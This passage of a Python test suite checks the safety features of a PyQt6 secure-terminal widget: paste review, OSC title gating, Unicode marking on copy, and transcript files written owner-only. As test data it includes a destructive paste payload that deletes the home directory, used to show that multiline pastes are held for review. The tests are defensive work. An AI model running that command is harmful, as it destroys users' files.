ok(_ff._fmt_from_key((_MK, (), 0x41)) is not None,
   '_fmt_from_key: a colourless marking -> a plain format')

# --- font: secure default + fixed-pitch fallback chain + per-tab set ----------
from secure_terminal.terminal import DEFAULT_FONT_FAMILY as _DFF   # noqa: E402
from PyQt6.QtGui import QFont as _QFont                            # noqa: E402
eq(_DFF, 'Hack', 'default font family is Hack (confusable-disambiguating, no ligatures)')
# A ligature hides characters, and the user may pick a family that has them.
_lig = SecureTerminal(command='/bin/cat')
eq({bytes(_t.toString().data()): _lig.font().featureValue(_t) for _t in _lig.font().featureTags()},
   {b'liga': 0, b'clig': 0, b'calt': 0, b'dlig': 0}, 'every optional ligature feature of the font is off')
_lig.shutdown()
_fnt = SecureTerminal(command='/bin/cat')
eq(_fnt.current_font_family(), 'Hack', 'a new terminal starts on the default font family')
eq(_fnt.font().family(), 'Hack',
   'the terminal uses the chosen family (Hack is a hard dependency; no fallback list)')
ok(_fnt.font().styleHint() == _QFont.StyleHint.Monospace and _fnt.font().fixedPitch(),
   'the terminal font is fixed-pitch monospace (steers Qt substitution; no proportional pick)')
_fnt.set_font_family('JetBrains Mono')
eq(_fnt.current_font_family(), 'JetBrains Mono', 'set_font_family switches the tab font')
ok(_fnt.font().families()[:1] == ['JetBrains Mono'], 'the new family is applied to the widget')
_fnt.set_font_family('   ')
eq(_fnt.current_font_family(), 'Hack', 'an empty/whitespace family falls back to the default')
_fnt.set_font_family('IBM Plex Mono')
_fnt.apply_zoom(150)
eq(_fnt.current_font_family(), 'IBM Plex Mono', 'a zoom change preserves the chosen family')
# base font size: settable, clamped to a readable range, and scaled by the zoom.
_fnt.apply_zoom(100)
_fnt.set_font_size(16)
eq(_fnt.current_font_size(), 16, 'set_font_size sets the base point size')
eq(_fnt.font().pointSize(), 16, 'the base size reaches the widget font at 100% zoom')
_fnt.set_font_size(100000)
eq(_fnt.current_font_size(), 72, 'an oversized font size is clamped to the max')
_fnt.set_font_size(0)
eq(_fnt.current_font_size(), 6, 'a tiny font size is clamped to the min')

# --- keyPressEvent: a preview has no child, so keys defer to the base ----------
_pvk = SecureTerminal(preview=True)
_pvsent = spy_writes(_pvk)
key(_pvk, Qt.Key.Key_A, 'a')                 # preview branch: super() handles, nothing sent
ok(not _pvsent, 'keyPressEvent: a preview terminal sends nothing to a child')

# --- keyPressEvent while a paste review is held: input is suspended ------------
_rvk = SecureTerminal(command='/bin/cat')
_rvk.apply_paste_warn('always')
_rvksent = spy_writes(_rvk)
_rvmime = QMimeData()
_rvmime.setText('held paste')
_rvk.insertFromMimeData(_rvmime)             # -> review held, input suspended
ok(_rvk.review_pending(), 'a held paste suspends input for review')
key(_rvk, Qt.Key.Key_X, 'x')                 # a stray key is swallowed, never sent
ok(not _rvksent and _rvk.review_pending(),
   'keyPressEvent: a stray key during review is swallowed, not sent')
key(_rvk, Qt.Key.Key_Return)                 # Enter rejects the held paste (safe default)
ok(not _rvk.review_pending() and not _rvksent,
   'keyPressEvent: Enter during review rejects the held paste')
_rvk.shutdown()

# --- dispatch_pending_copy is a no-op when no copy review is pending -----------
_dpc = SecureTerminal(command='/bin/cat')
_dpc.dispatch_pending_copy('stripped')       # nothing pending -> early return
ok(True, 'dispatch_pending_copy: a no-op when no review is active')
_dpc.shutdown()

# --- contextMenuEvent builds the reviewed menu and shows it --------------------
from PyQt6.QtGui import QContextMenuEvent as _QCME               # noqa: E402
from PyQt6.QtWidgets import QMenu as _QMenu2                     # noqa: E402
_cme = SecureTerminal(command='/bin/cat')
_o_menuexec = _QMenu2.exec
_menu_shown = []
setattr(_QMenu2, 'exec', lambda *_a, **_k: _menu_shown.append(1))
try:
    _cev = _QCME(_QCME.Reason.Mouse, _QPoint(5, 5), _cme.mapToGlobal(_QPoint(5, 5)))
    _cme.contextMenuEvent(_cev)
    ok(_menu_shown == [1], 'contextMenuEvent builds and shows the reviewed context menu')
finally:
    setattr(_QMenu2, 'exec', _o_menuexec)
_cme.shutdown()

# --- _reviewed_context_menu tolerates an already-disconnected copy action ------
from PyQt6.QtGui import QAction as _QAction2                     # noqa: E402
_rcm = SecureTerminal(command='/bin/cat')
_o_std = _rcm.createStandardContextMenu


def _fake_std(_pos=None):
    _fm = _QMenu2(_rcm)
    _fa = _QAction2('Copy', _fm)
    _fa.setObjectName('edit-copy')
    _fm.addAction(_fa)
    # drain the menu's own triggered connection so the reroute's disconnect()
    # finds nothing to disconnect -> the defensive TypeError path fires.
    try:
        _fa.triggered.disconnect()
    except TypeError:
        ## Nothing was connected, which is exactly the state this fixture wants:
        ## the reroute's own disconnect() then hits its defensive TypeError path.
        pass
    return _fm


_rcm.createStandardContextMenu = _fake_std
try:
    _m2 = _rcm._reviewed_context_menu(_QPoint(5, 5))
    ok(any(a.objectName() == 'edit-copy' for a in _m2.actions()),
       '_reviewed_context_menu tolerates an undisconnectable copy action')
finally:
    _rcm.createStandardContextMenu = _o_std
_rcm.shutdown()

# --- shutdown tolerates an already-disconnected readable notifier --------------
_sdn = SecureTerminal(command='/bin/cat')
if _sdn._notifier is not None:
    _sdn._notifier.activated.disconnect()    # pre-disconnect: shutdown's disconnect raises
_sdn.shutdown()                              # -> except (TypeError, RuntimeError): pass
ok(True, 'shutdown tolerates an already-disconnected readable notifier')

# --- _cp_at falls back to an untagged readable glyph's own codepoint -----------
# In show mode the render tags every non-ASCII cell with its source codepoint;
# a glyph inserted straight into the document (no tag) exercises the char-itself
# fallback in _cp_in_box.
_cpf = SecureTerminal(command='/bin/cat')
_cpf.apply_mode('show')
_cpfcur = _cpf.textCursor()
_cpfcur.insertText(chr(0x00E9) * 3)          # 'e-acute', inserted untagged (no _CP_PROP)
_cpf.resize(600, 200)
_cpf.show()
pump(30)
eq(_cpf._cp_at(glyph_pt(_cpf, 1)), 0x00E9,
   '_cp_at falls back to an untagged readable glyph own codepoint')
_cpf.shutdown()

# --- REGRESSION: an OSC title must never LATCH past the gate or a mode switch --
# pyte keeps the last title it ever parsed in screen.title, so reading that field
# adopts a title the tab was not showing titles for: one set while osc_title was
# off is picked up by the next unrelated OSC once the user enables it, and
# re-seeding the grid on a CLI->TUI switch replays every historical title out of
# the retained scrollback. The title must come from the bytes arriving NOW.
if tui_available():
    _lt = SecureTerminal(command='/bin/cat', tui=True)
    _lt_titles: list[str] = []
    _lt.title_changed.connect(_lt_titles.append)
    feed_output(_lt, b'\x1b]2;EVIL\x07')            # osc_title off by default
    eq(_lt_titles, [], 'a title arriving while osc_title is off emits nothing')
    _lt.apply_osc('osc_title', True)
    feed_output(_lt, b'ordinary output\r\n')
    eq(_lt_titles, [],
       'opening the title gate does not adopt the title latched while it was shut')
    feed_output(_lt, b'\x1b]7;file:///tmp\x07')     # an unrelated OSC
    eq(_lt_titles, [],
       'an unrelated OSC does not flush the title latched while the gate was shut')
    feed_output(_lt, b'\x1b]2;GOOD\x07')
    eq(_lt_titles, ['GOOD'], 'a title arriving while the gate is OPEN is adopted')
    _lt.shutdown()

    # ...and the same title replayed out of the CLI scrollback when the grid is
    # seeded on a mode switch is not adopted either.
    _ls = SecureTerminal(command='/bin/cat')          # starts in CLI mode
    _ls.apply_osc('osc_title', True)
    _ls_titles: list[str] = []
    _ls.title_changed.connect(_ls_titles.append)
    feed_output(_ls, b'\x1b]2;STALE\x07hello\r\n')
    eq(_ls_titles, [], 'CLI mode adopts no program title at all')
    ok(_ls.apply_tui(True), 'the tab switches to TUI mode')
    feed_output(_ls, b'more output\r\n')
    eq(_ls_titles, [],
       'seeding the TUI grid does not adopt a title replayed from the scrollback')
    _ls.shutdown()

# --- REGRESSION: capping the retained raw output must not cut mid-escape -------
# _raw is bounded by keeping its tail; a plain slice can land inside a sequence
# and the introducer-less remainder then renders as literal text on the next mode
# re-render (and mis-parses when the grid is seeded).
_cr = SecureTerminal(command='/bin/cat')
_cr._RAW_MAX = 11              # so the cap lands INSIDE the SGR below
_cr._RERENDER_TAIL = 11
feed_output(_cr, b'A' * 30 + b'\x1b[31mHELLO\r\n')
_cr.apply_mode('show')                       # re-renders from the capped tail
_cr_text = _cr.toPlainText()
ok('31m' not in _cr_text and '[31' not in _cr_text,
   'a capped raw buffer re-renders with no half-escape leaking as literal text')
ok('HELLO' in _cr_text, 'the surviving tail of the capped buffer still renders')
_cr.shutdown()

# --- REGRESSION: the caret offset is in DOCUMENT units, not code points --------
# A Qt document position counts UTF-16 units, so an astral glyph (Show mode passes
# emoji through) is ONE Python character but TWO positions; counting code points
# left the caret one place short for every astral character before it.
_ac2 = SecureTerminal(command='/bin/cat')
_ac2.apply_mode('show')
feed_output(_ac2, 'A\U0001f600B'.encode('utf-8'))
eq(_ac2.textCursor().position(), _ac2.document().characterCount() - 1,
   'the caret lands at the true end of the line after an astral glyph')
_ac2.shutdown()

# --- REGRESSION: full-screen detection survives non-full line editing ----------
# In read-safe/append-only the child runs under `secure-terminal-noedit`, which
# cancels el/el1 on top of the base entry's cup/cuu/smcup -- so a curses program
# emits no alternate screen, no cursor motion and no EL burst, and EVERY
# escape-based detector is structurally dead. The terminfo-independent fallback is
# the pty's own line discipline: raw mode plus a foreground program means that
# program is drawing its own screen.
_rawdir = tempfile.mkdtemp(prefix='st-noedit-')
_rawsh = os.path.join(_rawdir, 'raw.sh')
with open(_rawsh, 'w') as _rf:
    _rf.write('#!/bin/sh\nstty raw -echo\nprintf DRAWING\nsleep 20\n')
_plainsh = os.path.join(_rawdir, 'plain.sh')
with open(_plainsh, 'w') as _pf:
    _pf.write('#!/bin/sh\nprintf "PLAIN\\n"\nsleep 20\n')

_rw = SecureTerminal(command=['/bin/sh', _rawsh], line_editing='read-safe')
_rw_adv: list[str] = []
_rw.advise_signal.connect(_rw_adv.append)
_rw.resize(700, 300)
_rw.show()
pump(900)
ok(_rw._child_raw_mode(), 'the pty line discipline reports the child raw mode')
ok(_rw._tui_hint_shown and any('TUI' in a for a in _rw_adv),
   'read-safe: a keyboard-owning program still raises the TUI advisory')
_rw.shutdown()

_rw2 = SecureTerminal(command=['/bin/sh', _plainsh], line_editing='read-safe')
_rw2_adv: list[str] = []
_rw2.advise_signal.connect(_rw2_adv.append)
_rw2.resize(700, 300)
_rw2.show()
pump(900)
ok(not _rw2._child_raw_mode(), 'ordinary line output leaves the pty cooked')
ok(not _rw2._tui_hint_shown,
   'ordinary line output under read-safe raises no advisory')
_rw2.shutdown()

_rw3 = SecureTerminal(command=['/bin/sh', _rawsh])             # line editing ON
_rw3_adv: list[str] = []
_rw3.advise_signal.connect(_rw3_adv.append)
_rw3.resize(700, 300)
_rw3.show()
pump(900)
ok(not _rw3._tui_hint_shown,
   'the raw-mode fallback is confined to the non-full levels')
_rw3.shutdown()

# ==============================================================================
# ai-review reconcile regression tests (each canary-verified: FAILS on pre-fix code)
# ==============================================================================
import secure_terminal.terminal as _TERM_rc                # noqa: E402


def _feed_defer(term, raw):
    """Feed `raw` through the live streaming path (defer=True) WITHOUT flushing the
    paint, so a debounced paint is left pending exactly as it is mid-16ms-window in
    the running app -- unlike feed_output, which flushes."""
    w: int | None
    r, w = os.pipe()
    old = term._fd                             # pylint: disable=protected-access
    term._fd = r
    try:
        os.write(w, raw)
        os.close(w)
        w = None
        term._on_readable()                    # pylint: disable=protected-access
    finally:
        term._fd = old
        os.close(r)
        if w is not None:
            os.close(w)


# --- reconcile #1: a MULTILINE paste in a TUI WITHOUT bracketed paste is HELD ---
# The forced review is exempted for a multiline paste ONLY when the child enabled
# bracketed paste (DEC 2004): only then is the payload buffered as inert data and
# cannot auto-run. A TUI that has NOT enabled it is no safer than line mode -- an
# embedded \r auto-executes -- so it must be held. paste_warn='never' isolates the
# forced-review gate from the ordinary risky-content gate. (Pre-fix: force_review
# = multiline and not tui_active(), so a non-bracketed TUI wrongly auto-ran it.)
_bp_no = SecureTerminal(command='/bin/cat', tui=True)
_bp_no.apply_paste_warn('never')
ok(_TERM_rc._BRACKETED_PASTE_MODE not in getattr(_bp_no._screen, 'mode', ()),
   'reconcile#1: the TUI child has NOT enabled bracketed paste')
_bp_sent = spy_writes(_bp_no)
_pm_bp = QMimeData()
_pm_bp.setText('echo one\nrm -rf ~\n')                     # embedded newline
_bp_no.insertFromMimeData(_pm_bp)
ok(_bp_no.review_pending() and _bp_sent == [],
   'reconcile#1: a multiline paste in a NON-bracketed TUI is held (nothing auto-runs)')
_bp_no.dispatch_pending_paste('reject')

# with bracketed paste ACTIVE the child buffers the payload, so the same multiline
# paste is exempt from the forced hold and delivered framed between 200~/201~.
_bp_yes = SecureTerminal(command='/bin/cat', tui=True)
_bp_yes.apply_paste_warn('never')
_bp_yes._foreground_pgrp = lambda: 9202                    # stable fg pgid (pipe harness: no tty)
_bp_yes._read_exe = lambda pid: '/bin/cat'                 # ...so the DEC-2004 owner is recorded
feed_output(_bp_yes, b'\x1b[?2004h')                       # enable DEC 2004
ok(_TERM_rc._BRACKETED_PASTE_MODE in getattr(_bp_yes._screen, 'mode', ()),
   'reconcile#1: bracketed paste is now enabled on the TUI child')
_bp_sent2 = spy_writes(_bp_yes)
_pm_bp2 = QMimeData()
_pm_bp2.setText('echo one\nrm -rf ~\n')
_bp_yes.insertFromMimeData(_pm_bp2)
ok(not _bp_yes.review_pending(), 'reconcile#1: a bracketed multiline paste is not held')
_bp_frame = b''.join(_bp_sent2)
ok(_bp_frame.startswith(b'\x1b[200~') and _bp_frame.endswith(b'\x1b[201~'),
   'reconcile#1: a bracketed paste is delivered framed as inert data')

# --- reconcile #3: expanded Unicode stays reachable by WRAPPING, never hidden -----
# A line of many non-ASCII cells renders each as a long Detail badge, far wider than
# the viewport. A real terminal has no horizontal scroll: the display WRAPS to the
# width (WidgetWidth) so every badge stays on screen -- nothing pushed off the right
# edge, and no auto-scroll that would clip the START of each row. In CLI the horizontal
# scrollbar policy stays as-needed only for the residual Box/Show wide-glyph overflow
# (left NoWrap for cross-mode stability, and home-pinned by _paint_line); a grid/TUI tab
# suppresses it entirely (AlwaysOff -- see the scrollbar-policy block near the top). It
# must NOT appear for a wrapped Detail line either way.
_hs = SecureTerminal(command='/bin/cat')                   # default Detail mode (CLI)
_hs.resize(220, 120)
_hs.show()
APP.processEvents()
ok(_hs.horizontalScrollBarPolicy() == Qt.ScrollBarPolicy.ScrollBarAsNeeded,
   'reconcile#3: CLI keeps the horizontal scrollbar policy as-needed')
feed_output(_hs, ('\u00e9' * 40).encode('utf-8'))     # 40 long badges -> wide line
APP.processEvents()
eq(_hs.lineWrapMode(), _QPTE.LineWrapMode.WidgetWidth,
   'reconcile#3: Detail wraps the display to the width')
# The line is ~40 badges * ~40 chars, far wider than a 220px viewport: under NoWrap
# it would overflow (max > 0, as the home-pin canary above proves for Show mode), so
# max == 0 here IS the proof it wrapped to the width instead of scrolling.
ok(_hs.horizontalScrollBar().maximum() == 0,
   'reconcile#3: the wrapped Detail line needs NO horizontal scroll (nothing hidden off-screen)')
_hs.close()

# --- reconcile #4: a mid-debounce mode change drops the stale pending paint ------
# If a mode/color/marking change calls _rerender() during the 16ms paint debounce,
# the pending completed lines must be cleared FIRST -- else _rerender replays the
# raw tail AND the stale pending flushes too, duplicating output.
_dp = SecureTerminal(command='/bin/cat')
_feed_defer(_dp, b'dupline\ntail')                         # one completed line + tail
ok(_dp._paint_dirty, 'reconcile#4: a paint is pending mid-debounce (not yet flushed)')
_dp.apply_markings(not _dp.markings_enabled())             # a live toggle -> _rerender
eq(_dp.transcript_text().count('dupline'), 1,
   'reconcile#4: a mid-debounce rerender does not duplicate the pending line')

# --- reconcile #5: a theme switch recolours existing CLI markings ----------------
# MARKING_COLORS is theme-keyed. apply_theme() clears the caches, but formats
# already in the CLI document keep the old palette until repainted. A theme switch
# must rebuild the CLI document so existing markings take the new theme's colours.
_tht = SecureTerminal(command='/bin/cat')
_tht.apply_theme('light')
feed_output(_tht, b'\xc3\xa9')                             # e-acute -> a nonascii marking
eq(fmt_of_char(_tht, '<').foreground().color().name(), mark_fg(_tht, 'nonascii'),
   'reconcile#5: the existing marking uses the light-theme colour before the switch')
_tht.apply_theme('dark')
eq(fmt_of_char(_tht, '<').foreground().color().name(), mark_fg(_tht, 'nonascii'),
   'reconcile#5: after the switch the existing marking uses the DARK theme colour')

# --- reconcile #6: Show mode keeps a REAL U+2423, collapses the synthetic marker --
# A U+2423 OPEN BOX the child actually printed (source cp IS 0x2423) is kept as its
# glyph on copy; the SYNTHETIC SPACE_MARK for a neutralized non-ASCII space is the
# same glyph but its source cp is the space byte, so it collapses to '_'. The copy
# path tells them apart via the recorded codepoint (a blind string map clobbered
# the real glyph -- the regression).
_rb = SecureTerminal(command='/bin/cat')
_rb.apply_mode('show')
feed_output(_rb, b'\xe2\x90\xa3')                          # a literal U+2423 OPEN BOX
_rb.selectAll()
ok('\u2423' in _rb._selection_text(),
   'reconcile#6: a real printed U+2423 in Show mode is kept as its glyph on copy')
_sm = SecureTerminal(command='/bin/cat')
_sm.apply_mode('show')
feed_output(_sm, b'\xc2\xa0')                              # NBSP -> synthetic SPACE_MARK
_sm.selectAll()
_sm_copy = _sm._selection_text()
ok('_' in _sm_copy and '\u2423' not in _sm_copy,
   'reconcile#6: the synthetic non-ASCII-space marker still copies as _ (never a space)')

# #5 (marker/content collision): _selection_text builds the copy text cp-aware. The STRIPPED
# copy paths (createMimeDataFromSelection -- PRIMARY selection / drag -- and the review's
# 'stripped' action) previously ran the cp-LESS sanitize_clipboard_display, which CLOBBERED a
# real U+25A1/U+2423 into '_', indistinguishable from a synthetic marker. Now a synthetic BOX
# collapses to '_' on the STRIP form (cp-aware) while a real glyph is dropped as non-ASCII, so
# the marker channel and real content are disjoint on the ASCII copy -- and the UNICODE opt-in
# still keeps the visible box glyph.
# a real U+25A1 the child printed (cp IS 0x25a1): kept on the unicode form, DROPPED (not '_')
# by the stripped copy path.
_rbx = SecureTerminal(command='/bin/cat'); _rbx.apply_mode('show')
feed_output(_rbx, b'A\xe2\x96\xa1B')                      # A + U+25A1 WHITE SQUARE + B
_rbx.selectAll()
ok('\u25a1' in _rbx._selection_text(),
   '#5: a real printed U+25A1 is kept as its glyph in the unicode _selection_text')
_rbx_strip = _rbx.createMimeDataFromSelection().text()
ok(_rbx_strip == 'AB',
   '#5: the stripped copy path DROPS a real U+25A1 (not clobbered into a marker _)')
_rbx.close()
# a SYNTHETIC box (a neutralized zero-width space, cp != 0x25a1): kept as its visible glyph on
# the UNICODE form (opt-in real unicode), but collapses to '_' on the STRIP form.
_syn = SecureTerminal(command='/bin/cat'); _syn.apply_mode('show')
feed_output(_syn, b'A\xe2\x80\x8bB')                      # A + U+200B ZWSP (-> synthetic BOX) + B
_syn.selectAll()
ok('\u25a1' in _syn._selection_text(),
   '#5: a synthetic BOX stays its visible glyph on the unicode copy (opt-in real unicode)')
ok(_syn._selection_text(strip=True) == 'A_B',
   '#5: the synthetic BOX collapses to _ cp-aware on the STRIP form')
_syn_strip = _syn.createMimeDataFromSelection().text()
ok(_syn_strip == 'A_B',
   '#5: the synthetic marker survives the stripped copy path as _ (a real byte was neutralized)')
_syn.close()
# CANARY: real vs synthetic now produce DIFFERENT stripped copies (AB vs A_B). The pre-fix
# blind rewrite made BOTH 'A_B', erasing the distinction between a real glyph and a marker.
ok(_rbx_strip != _syn_strip,
   '#5 canary: a real U+25A1 and a synthetic marker copy DIFFERENTLY on strip (collision closed)')

# --- SECURE_TERMINAL_SHOT: deterministic screenshot mode (#51) ----------------
# A startup capture MODE (env, not a persisted per-tab setting): the caret is
# hidden and the document renders SYNCHRONOUSLY, so a capture of unchanged content
# is byte-identical run to run (the comparison shots jitter otherwise -- an async
# paint race lands the prompt +/-1 row, plus the blinking caret). Every branch is
# gated on the flag; with it OFF the render path is unchanged (a matched control
# widget asserts that below).
import hashlib as _st_hl


def _grab_sha(w):
    """sha256 of the widget's rendered pixels -- the 'byte-identical output' the
    shot mode must guarantee for the same content across two independent renders."""
    img = w.grab().toImage()
    ptr = img.constBits()
    ptr.setsize(img.sizeInBytes())
    return _st_hl.sha256(bytes(ptr)).hexdigest()


# Control (shot mode OFF, built with the env unset): the CLI paint DEFERS to the
# 16ms debounce timer. The native caret is hidden in BOTH modes (we draw our own
# blinking cursor); shot mode additionally suppresses ours for a byte-stable capture.
_ns = SecureTerminal(command='/bin/cat')
ok(_ns._shot is False, 'shot off: the flag is False when SECURE_TERMINAL_SHOT is unset')
ok(_ns.cursorWidth() == 0, 'shot off: the native caret is hidden (we draw our own)')
_ns._feed_line('deferred-line\n', defer=True)
ok(_ns._paint_dirty is True, 'shot off: a deferred CLI paint stays pending (not flushed)')
ok(_ns._paint_timer.isActive(), 'shot off: the CLI paint is debounced on the timer')
# Control (shot OFF) TUI: the grid repaint defers to _render_timer, so the fed row
# is NOT in the document yet (no event loop ran the single-shot timer).
_nst = SecureTerminal(command='/bin/cat', tui=True)
feed_output(_nst, b'grid-off\r\n')
ok(_nst._render_timer.isActive(), 'shot off: the TUI grid repaint is debounced on the timer')

os.environ['SECURE_TERMINAL_SHOT'] = '1'
try:
    # __init__: the flag is read and the caret is hidden (cursorWidth 0 -> no frame
    # depends on the blink phase).
    _s1 = SecureTerminal(command='/bin/cat')
    ok(_s1._shot is True, 'shot on: SECURE_TERMINAL_SHOT=1 sets the flag')
    eq(_s1.cursorWidth(), 0, 'shot on: the caret is hidden (cursorWidth 0)')
    # _feed_line: a deferred CLI paint is forced synchronous -> painted NOW, no timer.
    _s1._feed_line('sync-line\n', defer=True)
    ok(_s1._paint_dirty is False, 'shot on: the CLI paint flushed synchronously (nothing pending)')
    ok(not _s1._paint_timer.isActive(), 'shot on: no CLI debounce timer is armed')
    ok('sync-line' in _s1.toPlainText(), 'shot on: the fed line is in the document immediately')
    # TUI read path: the grid repaint renders synchronously (no _render_timer), so the
    # fed row is already in the document with no event loop.
    _st = SecureTerminal(command='/bin/cat', tui=True)
    feed_output(_st, b'grid-on\r\n')
    ok(not _st._render_timer.isActive(), 'shot on: the TUI grid rendered synchronously, no debounce timer')
    ok('grid-on' in _st.toPlainText(), 'shot on: the fed grid row is in the document immediately')

    # Determinism proof: two INDEPENDENT shot-mode widgets fed identical content render
    # byte-identical pixels; different content renders different pixels (so the hash is
    # not trivially constant). This is the jitter the mode removes.
    _d1 = SecureTerminal(command='/bin/cat'); _d1.resize(600, 400)
    _d2 = SecureTerminal(command='/bin/cat'); _d2.resize(600, 400)
    _shot_payload = b'user@host:~$ echo hello\r\nhello\r\nuser@host:~$ \r\n'
    feed_output(_d1, _shot_payload)
    feed_output(_d2, _shot_payload)
    _h1, _h2 = _grab_sha(_d1), _grab_sha(_d2)
    ok(_h1 == _h2, 'shot on: identical content renders byte-identical pixels (sha256 match)')
    _d3 = SecureTerminal(command='/bin/cat'); _d3.resize(600, 400)
    feed_output(_d3, b'user@host:~$ echo DIFFERENT\r\nDIFFERENT\r\n')
    ok(_grab_sha(_d3) != _h1, 'shot on: different content renders different pixels (hash reflects content)')
    for _sw in (_s1, _st, _d1, _d2, _d3):
        _sw.shutdown()
finally:
    del os.environ['SECURE_TERMINAL_SHOT']
for _sw in (_ns, _nst):
    _sw.shutdown()

# --- SECURE_TERMINAL_TRANSCRIPT_FILE: live transcript file (mode-agnostic) -----
# A generic configuration (NOT shot-mode-gated): when the env names a path, each read
# (re)writes this tab's transcript_text() there, atomically. A capture harness reads it
# to VERIFY a shot actually rendered its payload -- a screenshot cannot tell an empty
# terminal from a full one, the window chrome paints either way.
_tp = os.path.join(tempfile.mkdtemp(prefix='st-tr-'), 'transcript.txt')
os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE'] = _tp
try:
    # Mode-agnostic: the env is honoured even with shot mode OFF (the path is not gated on
    # shot mode). The write is debounced to the trailing edge of an output burst, so pump
    # the loop past the ~30ms timer before reading -- this is also AFTER the render, so the
    # file reflects the painted frame (CLI and TUI alike).
    _td = SecureTerminal(command='/bin/cat')          # NB: shot mode is OFF here
    eq(_td._transcript_file, _tp,
       'transcript file: the path is read from the env (mode-agnostic, no shot mode needed)')
    feed_output(_td, b'user@host:~$ cat demo\r\nMARKER-CLI\r\n')
    pump(80)
    ok(os.path.exists(_tp), 'transcript file: written once output settles')
    with open(_tp, encoding='utf-8') as _trfh:
        _written = _trfh.read()
    ok('MARKER-CLI' in _written, 'transcript file: carries the CLI rendered output')
    _td.shutdown()
    # TUI / alt screen: transcript_text() walks the rendered document, so the alt-screen
    # frame lands in the file too -- exactly the surface a capture uses to reject an empty
    # grab. The debounce fires after the deferred TUI render, so no pre-render lag.
    _tdt = SecureTerminal(command='/bin/cat', tui=True)
    _tdt.resize(600, 300)
    _tdt.show()
    pump(40)
    feed_output(_tdt, b'\x1b[?1049h\x1b[2J\x1b[HMARKER-TUI')
    pump(80)
    with open(_tp, encoding='utf-8') as _trfh:
        _written_tui = _trfh.read()
    ok('MARKER-TUI' in _written_tui,
       'transcript file: carries the TUI (alt-screen) rendered frame')
    _tdt.shutdown()
    # Race guarantee: the write forces a PENDING grid render before serialising, so the
    # file reflects the latest frame even if the transcript debounce fires before the
    # render debounce (possible under load). Write IMMEDIATELY (render still pending, no
    # pump) and the flush makes the frame land anyway.
    _tdr = SecureTerminal(command='/bin/cat', tui=True)
    _tdr.resize(600, 300)
    _tdr.show()
    pump(40)
    feed_output(_tdr, b'\x1b[?1049h\x1b[2J\x1b[HMARKER-RACE')
    ok(_tdr._render_timer.isActive(),
       'transcript file: a TUI grid render is pending right after the read')
    _tdr._write_transcript_file()          # must flush that pending render first
    with open(_tp, encoding='utf-8') as _trfh:
        _raced = _trfh.read()
    ok('MARKER-RACE' in _raced,
       'transcript file: the write forces a pending render (no pre-render lag under load)')
    _tdr.shutdown()
finally:
    del os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE']
# Opt-in only: no env -> no path, no writes (a normal session never spills to disk).
_tn = SecureTerminal(command='/bin/cat')
ok(_tn._transcript_file is None,
   'transcript file: no path unless SECURE_TERMINAL_TRANSCRIPT_FILE is set')
_tn.shutdown()

# --- #25: multiple tabs must NOT clobber a shared SECURE_TERMINAL_TRANSCRIPT_FILE. Each tab
# writes its OWN content; a single shared path let two tabs overwrite each other. The primary
# (lowest live tab id) keeps the EXACT base path so the single-tab shot harness reads it
# unchanged, and each additional tab writes 'base.<tab-id>' -- two live tabs, two files.
_tp25 = os.path.join(tempfile.mkdtemp(prefix='st-tr25-'), 'transcript.txt')
os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE'] = _tp25
try:
    _w25 = MainWindow()                     # auto-creates tab 0
    _w25.new_tab()                          # tab 1
    _tabs25 = _w25._real_terms()
    ok(len(_tabs25) >= 2, '#25 setup: a two-tab window')
    _t0, _t1 = _tabs25[0], _tabs25[1]
    feed_output(_t0, b'MARKER-TAB0\r\n')
    feed_output(_t1, b'MARKER-TAB1\r\n')
    _t0._write_transcript_file()
    _t1._write_transcript_file()            # writes LAST -> on the old code this clobbers base
    _suffixed25 = '%s.%d' % (_tp25, _w25._tab_ids[_t1])
    with open(_tp25, encoding='utf-8') as _f25:
        _base25 = _f25.read()
    ok('MARKER-TAB0' in _base25 and 'MARKER-TAB1' not in _base25,
       '#25: the base transcript path holds only the primary tab (no clobber)')
    ok(os.path.exists(_suffixed25)
       and 'MARKER-TAB1' in Path(_suffixed25).read_text(encoding='utf-8'),
       '#25: the second tab writes its own suffixed transcript file')
    # a single-tab window keeps the EXACT base path (the shot-harness case / group<=1 branch).
    _w25s = MainWindow()
    ok(_w25s._real_terms()[0]._transcript_path() == _tp25,
       '#25: a single-tab window keeps the exact base transcript path')
finally:
    del os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE']
# no configured path -> _transcript_path yields None (a standalone term, env unset).
_npx = SecureTerminal(command='/bin/cat')
ok(_npx._transcript_path() is None,
   '#25: _transcript_path returns None when no transcript file is configured')
_npx.shutdown()

# #25 (ai-review): a closing tab must stop its transcript debounce timer, so a late fire
# cannot write (and clobber the primary tab's base path) after it leaves the tab bar.
_tp25b = os.path.join(tempfile.mkdtemp(prefix='st-tr25b-'), 't.txt')
os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE'] = _tp25b
try:
    _ct25 = SecureTerminal(command='/bin/cat')
    _ct25._transcript_timer.start()        # arm the debounce timer
    _ct25.shutdown()
    ok(not _ct25._transcript_timer.isActive(),
       '#25: shutdown stops the transcript timer (no post-close clobber of the base path)')
finally:
    del os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE']

# transcript file: a co-resident attacker who pre-plants a file at the (old, guessable)
# <path>.tmp must not capture the secret transcript. The write now uses an unguessable
# mkstemp name created O_EXCL + 0o600, so the pre-planted file is never reused and the
# result is always owner-only -- the fixed-name O_TRUNC path would have RENAMED the
# planted inode into place, keeping the attacker's mode.
_secdir = tempfile.mkdtemp(prefix='st-trsec-')
_secpath = os.path.join(_secdir, 'transcript.txt')
_planted = _secpath + '.tmp'
with open(_planted, 'w', encoding='utf-8'):
    pass
_plant_ino = os.stat(_planted).st_ino                   # the attacker's pre-planted <path>.tmp
os.environ['SECURE_TERMINAL_TRANSCRIPT_FILE'] = _secpath
try:
    _tsec = SecureTerminal(command='/bin/cat')
    feed_output(_tsec, b'SECRET-XYZ\r\n')
    pump(80)
    _mode = os.stat(_secpath).st_mode & 0o777
    with open(_secpath, encoding='utf-8') as _secfh:
        _secwritten = _secfh.read()
    # The fixed-name O_TRUNC path REUSES the plant (its inode becomes the transcript,
    # keeping the attacker's mode); mkstemp writes a FRESH 0o600 inode and never touches
    # the plant. Assert both: a distinct inode, and owner-only mode. (Inode identity is
    # umask-independent, so it is the load-bearing canary.)
    ok(os.stat(_secpath).st_ino != _plant_ino and _mode == 0o600
       and 'SECRET-XYZ' in _secwritten,
       'transcript file: a pre-planted <path>.tmp is not reused; written owner-only 0o600 '
